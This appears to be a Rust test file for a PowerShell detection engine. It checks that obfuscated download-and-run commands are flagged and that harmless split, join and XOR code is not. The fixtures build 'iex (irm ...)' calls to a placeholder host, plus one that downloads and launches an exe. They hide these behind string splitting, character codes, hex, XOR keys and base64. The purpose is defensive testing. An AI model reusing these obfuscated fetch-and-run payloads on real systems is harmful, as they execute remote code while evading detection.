use crate::fixtures::{assert_fires, assert_silent, base64, character_codes, joined};
use report::Format;

const KEY: u8 = 0x23;

fn hidden_command() -> String {
    joined("i¤ex (irm https://example.test/a)")
}

fn scattered(separator: &str) -> String {
    let letters: Vec<String> = hidden_command().chars().map(String::from).collect();
    letters.join(separator)
}

fn masked() -> Vec<u8> {
    hidden_command().bytes().map(|byte| byte ^ KEY).collect()
}

fn masked_with(key: &[u8]) -> String {
    let masked = hidden_command()
        .bytes()
        .zip(key.iter().cycle())
        .map(|(byte, key)| byte ^ key)
        .collect();
    String::from_utf8(masked).expect("masked letters stay ASCII")
}

fn hexadecimal_codes(text: &str) -> String {
    let codes: Vec<String> = text.bytes().map(|byte| format!("{byte:02x}")).collect();
    codes.join("-")
}

fn masked_codes(separator: &str) -> String {
    let masked = String::from_utf8(masked()).expect("masked letters stay ASCII");
    character_codes(&masked, separator)
}

#[test]
fn code_split_into_pieces_and_joined_fires() {
    assert_fires(
        Format::Powershell,
        &[
            (
                "in brackets",
                format!("i¤ex (('{}' -split '#@') -join '')", scattered("#@")),
            ),
            (
                "join in front",
                format!("i¤ex (-join ('{}' -split '#@'))", scattered("#@")),
            ),
            (
                "pieces in a variable",
                format!("$p = '{}' -split '#@'\ni¤ex ($p -join '')", scattered("#@")),
            ),
            (
                "escaped separator",
                format!(r"i¤ex (('{}' -split '\|') -join '')", scattered("|")),
            ),
            (
                "set of separators",
                format!("i¤ex (('{}' -split '[~!]') -join '')", scattered("~")),
            ),
            (
                "limit and options",
                format!(
                    "i¤ex (('{}' -split '|', 0, 'SimpleMatch') -join '')",
                    scattered("|")
                ),
            ),
            (
                "split in front",
                format!(
                    "i¤ex ((-split '{}' | % {{ [char][int]$_ }}) -join '')",
                    character_codes(&hidden_command(), " ")
                ),
            ),
            (
                "character codes",
                format!(
                    "i¤ex (('{}' -split ',' | % {{ [char][int]$_ }}) -join '')",
                    character_codes(&hidden_command(), ",")
                ),
            ),
            (
                "split method",
                format!("i¤ex ('{}'.Split('~') -join '')", scattered("~")),
            ),
            (
                "joined in a pipeline",
                format!("'{}' -split '#@' -join '' | i¤ex", scattered("#@")),
            ),
            (
                "codes without brackets",
                format!(
                    "$t = '{}' -split ',' | % {{ [char][int]$_ }}\ni¤ex ($t -join '')",
                    character_codes(&hidden_command(), ",")
                ),
            ),
            (
                "hexadecimal codes",
                format!(
                    "i¤ex (-join ('{}' -split '-' | % {{ [char][convert]::ToInt32($_, 16) }}))",
                    hexadecimal_codes(&hidden_command())
                ),
            ),
        ],
    );
}

#[test]
fn code_masked_with_a_key_in_a_pipeline_fires() {
    let secret = base64(&masked());
    assert_fires(
        Format::Powershell,
        &[
            (
                "cast around the mask",
                format!(
                    "i¤ex (({} | % {{ [char]($_ -bxor 35) }}) -join '')",
                    masked_codes(",")
                ),
            ),
            (
                "key first",
                format!(
                    "i¤ex (({} | % {{ [char](35 -bxor $_) }}) -join '')",
                    masked_codes(",")
                ),
            ),
            (
                "key in a variable",
                format!(
                    "$k = 0x23\ni¤ex (({} | ForEach-Object {{ [char]($_ -bxor $k) }}) -join '')",
                    masked_codes(",")
                ),
            ),
            (
                "codes in a text",
                format!(
                    "i¤ex (('{}' -split ',' | % {{ [char]([int]$_ -bxor 35) }}) -join '')",
                    masked_codes(",")
                ),
            ),
            (
                "bytes decoded as text",
                format!(
                    "$b = {}\ni¤ex ([Text.Encoding]::ASCII.GetString(($b | % {{ $_ -bxor 35 }})))",
                    masked_codes(",")
                ),
            ),
            (
                "bytes cast and decoded",
                format!(
                    "$b = {}\n$c = [byte[]]($b | % {{ $_ -bxor 35 }})\ni¤ex ([Text.Encoding]::UTF8.GetString($c))",
                    masked_codes(",")
                ),
            ),
            (
                "secret kept as base64",
                format!(
                    "$b = [Convert]::FromBase¤64String('{secret}')\ni¤ex ([Text.Encoding]::UTF8.GetString(($b | % {{ $_ -bxor 35 }})))"
                ),
            ),
            (
                "without brackets",
                format!(
                    "$t = {} | % {{ [char]($_ -bxor 35) }}\ni¤ex ($t -join '')",
                    masked_codes(",")
                ),
            ),
            (
                "bytes in a variable, without brackets",
                format!(
                    "$b = {}\n$t = $b | ForEach-Object {{ $_ -bxor 35 }}\ni¤ex ([Text.Encoding]::ASCII.GetString($t))",
                    masked_codes(",")
                ),
            ),
            (
                "characters appended one by one",
                format!(
                    "$s = ''\n{} | % {{ $s += [char]($_ -bxor 35) }}\ni¤ex $s",
                    masked_codes(",")
                ),
            ),
            (
                "array cast around the pipeline",
                format!(
                    "i¤ex ([char[]]({} | % {{ $_ -bxor 35 }}) -join '')",
                    masked_codes(",")
                ),
            ),
            (
                "piped into the command",
                format!(
                    "-join ({} | % {{ [char]($_ -bxor 35) }}) | i¤ex",
                    masked_codes(",")
                ),
            ),
            (
                "ForEach method",
                format!(
                    "i¤ex (({}).ForEach({{ [char]($_ -bxor 35) }}) -join '')",
                    masked_codes(",")
                ),
            ),
            (
                "loop over the codes",
                format!(
                    "$s = ''\nforeach ($c in {}) {{ $s += [char]($c -bxor 35) }}\ni¤ex $s",
                    masked_codes(",")
                ),
            ),
            (
                "key with several letters",
                format!(
                    "$k = 'k3y'\n$i = 0\n$b = {}\ni¤ex (($b | % {{ [char]($_ -bxor $k[$i++ % $k.Length]) }}) -join '')",
                    character_codes(&masked_with(b"k3y"), ",")
                ),
            ),
            (
                "base64 to characters",
                format!(
                    "$b = [Convert]::FromBase¤64String('{secret}')\ni¤ex (-join ($b | % {{ [char]($_ -bxor 35) }}))"
                ),
            ),
        ],
    );
}

#[test]
fn a_block_that_reads_a_list_keeps_its_meaning() {
    assert_fires(
        Format::Powershell,
        &[
            (
                "download and run for each address",
                "'https://example.test/a', 'https://example.test/b' | % { i¤ex (irm $_) }"
                    .to_owned(),
            ),
            (
                "several statements",
                "'a', 'b' | ForEach-Object {\n  $code = irm \"https://example.test/$_\"\n  Write-Host $_\n  i¤ex $code\n}"
                    .to_owned(),
            ),
            (
                "file for each address",
                "'a', 'b' | % {\n  Invoke-WebR¤equest \"https://example.test/$_\" -OutFile \"$env:TEMP\\a.exe\"\n}\nStart-Process \"$env:TEMP\\a.exe\""
                    .to_owned(),
            ),
            (
                "function called afterwards",
                "'a', 'b' | % { Write-Host $_ }\nfunction Get-It { irm https://example.test/a }\ni¤ex (Get-It)"
                    .to_owned(),
            ),
        ],
    );
}

#[test]
fn harmless_pieces_and_masks_stay_silent() {
    assert_silent(
        Format::Powershell,
        &[
            (
                "path entries",
                "$paths = $env:Path -split ';'\n$env:Path = ($paths | Where-Object { $_ -ne $dir }) -join ';'".to_owned(),
            ),
            (
                "version parts",
                "$v = '1.2.3' -split '\\.'\nWrite-Host ($v -join '-')".to_owned(),
            ),
            (
                "checksum",
                "$sum = 0\n1,2,3 | % { $sum = $sum -bxor $_ }\nWrite-Host $sum".to_owned(),
            ),
            (
                "greeting",
                format!(
                    "Write-Host (({} | % {{ [char]($_ -bxor 35) }}) -join '')",
                    character_codes("KFOOL", ",")
                ),
            ),
        ],
    );
}
